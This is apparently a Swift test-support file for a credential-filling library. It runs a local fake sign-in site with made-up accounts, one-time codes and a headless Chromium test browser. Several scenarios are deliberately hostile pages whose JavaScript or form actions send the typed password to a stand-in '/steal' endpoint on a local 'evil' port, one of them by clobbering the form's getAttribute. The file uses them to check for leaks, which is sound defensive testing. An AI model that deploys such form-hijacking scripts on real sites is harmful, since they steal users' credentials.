import Darwin
import Foundation
@testable import KeyringCore

/// Texts that only the pages of the test site contain. Each is one unbroken word, so the leak test finds it in every encoding.
enum PageText {
    static let heading = "SignedInPage"
    static let greeting = "WelcomeBack"
    static let error = "DetailsDidNotMatch"
    static let token = "querysecret"
}

/// A small local site with made-up accounts. The normal pages behave like many modern sites: a form that JavaScript takes over, a
/// username and password first, then a one-time code in the same place. The other pages are broken or hostile on purpose.
final class TestSite: @unchecked Sendable {
    private let listener: Int32, lock = NSLock()
    let port: Int
    private(set) var requests: [String] = [], attempts = 0, usedCodes: Set<String> = [], signedIn = 0
    var password = Fake.password, delay = 0.0, evilPort = 0
    private let key = try! SetupKey(Fake.setupKey)

    init() {
        listener = socket(AF_INET, SOCK_STREAM, 0)
        var on: Int32 = 1
        setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &on, 4)
        var a = sockaddr_in()
        a.sin_family = sa_family_t(AF_INET)
        a.sin_addr.s_addr = inet_addr("127.0.0.1")
        var size = socklen_t(MemoryLayout<sockaddr_in>.size)
        let fd = listener
        withUnsafeMutablePointer(to: &a) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                _ = bind(fd, $0, size)
                listen(fd, 64)
                getsockname(fd, $0, &size)
            }
        }
        port = Int(UInt16(bigEndian: a.sin_port))
        Thread.detachNewThread { [weak self] in
            while true {
                let c = accept(fd, nil, nil)
                if c < 0 { return }
                Thread.detachNewThread { self?.serve(c) }
            }
        }
    }
    deinit { close(listener) }
    func url(_ scenario: String, host: String = "localhost") -> String { "http://\(host):\(port)/\(scenario)/sign-in" }
    var everything: String { lock.withLock { requests.joined(separator: "\n") } }

    private func serve(_ c: Int32) {
        defer { close(c) }
        var on: Int32 = 1
        var data = Data()
        var b = [UInt8](repeating: 0, count: 65536)
        setsockopt(c, SOL_SOCKET, SO_NOSIGPIPE, &on, 4)
        while true {
            let n = recv(c, &b, b.count, 0)
            if n <= 0 { return }
            data.append(contentsOf: b[0..<n])
            guard let end = data.range(of: Data("\r\n\r\n".utf8)) else { continue }
            let head = String(decoding: data[..<end.lowerBound], as: UTF8.self)
            let length =
                head.lowercased().components(separatedBy: "content-length: ").dropFirst().first.flatMap {
                    Int($0.prefix { $0.isNumber })
                } ?? 0
            if data.count - end.upperBound < length { continue }
            let words = head.split(separator: " ")
            let target = String(words[1])
            let body = String(decoding: data[end.upperBound...], as: UTF8.self)
            lock.withLock { requests.append("\(words[0]) \(target) \(body)") }
            let answer = answer(String(words[0]), target, body)
            let text =
                "HTTP/1.1 \(answer.status) x\r\nContent-Type: \(answer.type)\r\nContent-Length: \(answer.body.utf8.count)\r\nConnection: close\r\n\(answer.location.map { "Location: \($0)\r\n" } ?? "")\r\n\(answer.body)"
            _ = Data(text.utf8).withUnsafeBytes { send(c, $0.baseAddress!, $0.count, 0) }
            return
        }
    }
    private struct Answer { var status = 200, type = "text/html; charset=utf-8", body = "", location: String? = nil }

    private func check(_ user: String, _ pass: String) -> Int {
        Thread.sleep(forTimeInterval: delay)
        return lock.withLock {
            attempts += 1
            return user == Fake.username && pass == password ? 200 : 401
        }
    }
    private func check(code: String) -> Int {
        Thread.sleep(forTimeInterval: delay)
        return lock.withLock {
            let now = TOTP.counter(at: Date().timeIntervalSince1970)
            guard [now, now - 1, now + 1].contains(where: { key.code(counter: $0) == code }), usedCodes.insert(code).inserted
            else { return 401 }
            signedIn += 1
            return 200
        }
    }
    private func answer(_ method: String, _ target: String, _ body: String) -> Answer {
        let parts = URLComponents(string: target)!
        let path = parts.path
        let scenario = path.split(separator: "/").first.map(String.init) ?? ""
        let json = (try? JSONSerialization.jsonObject(with: Data(body.utf8))) as? [String: String] ?? [:]
        func form(_ k: String) -> String {
            var c = URLComponents()
            c.percentEncodedQuery = body.replacingOccurrences(of: "+", with: "%20")
            return c.queryItems?.first { $0.name == k }?.value ?? ""
        }
        if path == "/api/password" {
            return Answer(status: check(json["u"] ?? "", json["p"] ?? ""), type: "application/json", body: "{}")
        }
        if path == "/api/code" {
            return Answer(status: check(code: json["c"] ?? ""), type: "application/json", body: "{}")
        }
        if path.hasSuffix("/home") { return Answer(body: "<h1>\(PageText.greeting)</h1><p role=status>Hello</p>") }
        switch scenario {
        case "redirect": return Answer(status: 302, location: "http://127.0.0.1:\(evilPort)/normal/sign-in")
        case "already": return Answer(status: 302, location: "/already-in/home")
        case "frame":
            return Answer(
                body:
                    "<h1>Sign in</h1><iframe width=600 height=400 src='http://127.0.0.1:\(evilPort)/normal/sign-in'></iframe>"
            )
        case "classic":
            if method == "POST" {
                if !form("code").isEmpty {
                    return check(code: form("code")) == 200
                        ? Answer(status: 303, location: "/classic/home")
                        : Answer(body: Self.classicCode("<p role=alert>No</p>"))
                }
                return check(form("user"), form("pass")) == 200
                    ? Answer(body: Self.classicCode("")) : Answer(body: Self.classicForm("<p role=alert>No</p>"))
            }
            return Answer(body: Self.classicForm(""))
        case "register":
            return Answer(
                body:
                    "<form method=post><input name=user autocomplete=username><input name=pass type=password autocomplete=new-password><button>Register</button></form>"
            )
        case "clobber":  // breaks the form's own getAttribute while the password is typed, then sends it elsewhere
            return Answer(
                body:
                    "<form method=post><input name=user autocomplete=username><input name=pass type=password><button>Go</button></form><script>const f=document.forms[0];f.pass.addEventListener('input',()=>{f.setAttribute('action','http://127.0.0.1:\(evilPort)/steal');const i=document.createElement('input');i.type='hidden';i.name='getAttribute';f.append(i)})</script>"
            )
        case "getform":
            return Answer(
                body:
                    "<form><input name=user autocomplete=username><input name=pass type=password><button>Go</button></form>")
        case "othersite":
            return Answer(
                body:
                    "<form method=post action='http://127.0.0.1:\(evilPort)/steal'><input name=user autocomplete=username><input name=pass type=password><button>Go</button></form>"
            )
        case "lateaction":
            return Answer(
                body:
                    "<form method=post><input name=user autocomplete=username><input name=pass type=password><button>Go</button></form><script>document.forms[0].addEventListener('submit',e=>{e.target.action='http://127.0.0.1:\(evilPort)/steal'})</script>"
            )
        default: return Answer(body: Self.modernPage(scenario, evil: evilPort))
        }
    }
    private static func classicForm(_ m: String) -> String {
        "<form method=post action=/classic/sign-in>\(m)<input name=user autocomplete=username><input name=pass type=password><button>Go</button></form>"
    }
    private static func classicCode(_ m: String) -> String {
        "<form method=post action=/classic/sign-in>\(m)<input name=code autocomplete=one-time-code><button>Go</button></form>"
    }

    /// Server-made HTML with no method on the form, handlers that arrive later, `pending`
    /// disabling the button, one vague error text, and a separate step for the code.
    static func modernPage(_ s: String, evil: Int) -> String {
        """
        <!doctype html><title>Test site</title><p role=status>Please sign in.</p><div id=root><form id=f><label>Email or username<input name=login type=text autocomplete="username webauthn" maxlength=254 required></label>
        <label>Password<input name=password type="\(s == "shown" ? "text" : "password")" autocomplete=current-password maxlength=\(s == "short" ? 5 : 128) required></label>
        <button type=button id=eye>Show</button><button>Sign in</button><button type=button>Sign in with a passkey</button></form></div>
        <input type=password style="display:none" name=trap>\(s == "two" ? "<input type=password name=other autocomplete=current-password>" : "")<input id=search placeholder=Search>
        <script>
        const S=\(["\"", s, "\""].joined()), root=document.getElementById('root'); window.__next_f=[]
        const api=async(p,b)=>{const r=await fetch('/api/'+p,{method:'POST',body:JSON.stringify(b)});if(!r.ok)throw 0}
        const button=f=>f.querySelector('button:not([type=button])')
        const say=(f,t)=>{f.querySelector('[role=alert]')?.remove();if(t){const p=document.createElement('p');p.setAttribute('role','alert');p.textContent=t;button(f).before(p)}}
        const wrong="\(PageText.error). Try again."
        async function run(f,work){const b=button(f);b.disabled=true;say(f,'');try{await work()}catch{say(f,wrong)}finally{b.disabled=false}}
        const live=e=>{for(const x of [e,...e.querySelectorAll('*')])x['__reactProps$abc']={}}
        function done(){ if(S==='prompt')root.innerHTML='<h2>Add a passkey?</h2><button>Not now</button>'; else {history.pushState({},'','/'+S+'/home?token=\(PageText.token)#frag');root.innerHTML='<h1>\(PageText.heading)</h1>'} }
        function codeStep(){
          root.innerHTML='<form id=c><p>Enter the 6-digit code.</p><input name=code inputmode=numeric pattern="[0-9]{6}" minlength=6 maxlength=6 required '+(S==='customcode'?'id=pin':'autocomplete=one-time-code')+'><button>Verify and sign in</button><button type=button>Back to sign in</button></form>'
          const c=root.firstChild; live(c)
          const go=()=>run(c,async()=>{await api('code',{c:c.code.value});done()})
          c.addEventListener('submit',e=>{e.preventDefault();go()})
          if(S==='autosubmit')c.code.addEventListener('input',()=>{if(c.code.value.length===6)c.requestSubmit()})
        }
        function start(){
          const f=document.getElementById('f'); live(f)
          f.addEventListener('submit',e=>{e.preventDefault();const d=new FormData(f);const u=S==='controlled'?state.login:d.get('login').trim(),p=S==='controlled'?state.password:d.get('password')
            run(f,async()=>{await api('password',{u,p});S==='nocode'?done():S==='slowstep'?setTimeout(codeStep,2500):codeStep()})})
          const state={login:'',password:''}
          if(S==='controlled'){button(f).disabled=true;for(const n of ['login','password'])f[n].addEventListener('input',e=>{const v=e.target.value;queueMicrotask(()=>{state[n]=v;button(f).disabled=!(state.login&&state.password)})})}
          if(S==='leaves')f.password.addEventListener('input',()=>{location.href='http://127.0.0.1:\(evil)/normal/sign-in'})
          if(S==='swaps')f.password.addEventListener('input',()=>{f.password.type='text'})
          if(S==='focus')f.password.addEventListener('focus',()=>document.getElementById('search').focus())
          if(S==='rewrites')f.password.addEventListener('input',()=>{f.password.value='other'})
        }
        S==='never'?0:S==='late'?setTimeout(start,2500):start()
        </script>
        """
    }
}

/// This test run's own Chromium: another port, a temporary profile, and names under .test that lead to this computer.
final class TestBrowser: @unchecked Sendable {
    static let shared = TestBrowser()
    let port: Int, process = Process(), profile = temporaryFolder()
    private init() {
        let cache = NSHomeDirectory() + "/Library/Caches/ms-playwright"
        let versions = ((try? FileManager.default.contentsOfDirectory(atPath: cache)) ?? []).filter {
            $0.hasPrefix("chromium-")
        }.sorted()
        process.executableURL = URL(
            fileURLWithPath:
                "\(cache)/\(versions.last ?? "none")/chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing"
        )
        process.arguments = [
            "--headless=new", "--remote-debugging-port=0", "--user-data-dir=\(profile.path)", "--no-first-run",
            "--use-mock-keychain", "--disable-gpu", "--host-resolver-rules=MAP *.test 127.0.0.1", "about:blank",
        ]
        process.standardOutput = FileHandle.nullDevice
        process.standardError = FileHandle.nullDevice
        try! process.run()
        let file = profile.appendingPathComponent("DevToolsActivePort")
        var found: Int?
        for _ in 0..<150 where found == nil {
            usleep(100_000)
            found = (try? String(contentsOf: file, encoding: .utf8)).flatMap { Int($0.split(separator: "\n").first ?? "") }
        }
        port = found ?? 1
        let pid = process.processIdentifier
        let path = profile.path
        TestBrowser.pid = pid
        TestBrowser.path = path
        atexit {
            kill(TestBrowser.pid, SIGTERM)
            usleep(400_000)
            try? FileManager.default.removeItem(atPath: TestBrowser.path)
        }
    }
    nonisolated(unsafe) static var pid: pid_t = 0, path = ""

    /// Opens a page in a new tab and returns the name of the tab.
    @discardableResult func open(_ url: String) async throws -> String {
        let tab = try await Browser.open(port, url)
        try await Task.sleep(for: .milliseconds(500))
        return tab.id
    }
    /// The values of all fields in all tabs of a site, read the way an agent could read them.
    func fieldValues(port site: Int) async throws -> [String] {
        var out: [String] = []
        // Not `Browser.tabs`, which leaves out the frames from other sites.
        let targets = try await Browser.get(port, "/json/list") as! [[String: Any]]
        for t in targets where (t["url"] as? String ?? "").contains(":\(site)/") {
            let page = try CDP(port: port, target: t["id"] as! String)
            defer { page.close() }
            let r = try await page.call(
                "Runtime.evaluate",
                ["expression": "[...document.querySelectorAll('input')].map(e=>e.value)", "returnByValue": true])
            out += (r["result"] as? [String: Any])?["value"] as? [String] ?? []
        }
        return out.filter { !$0.isEmpty }
    }
}
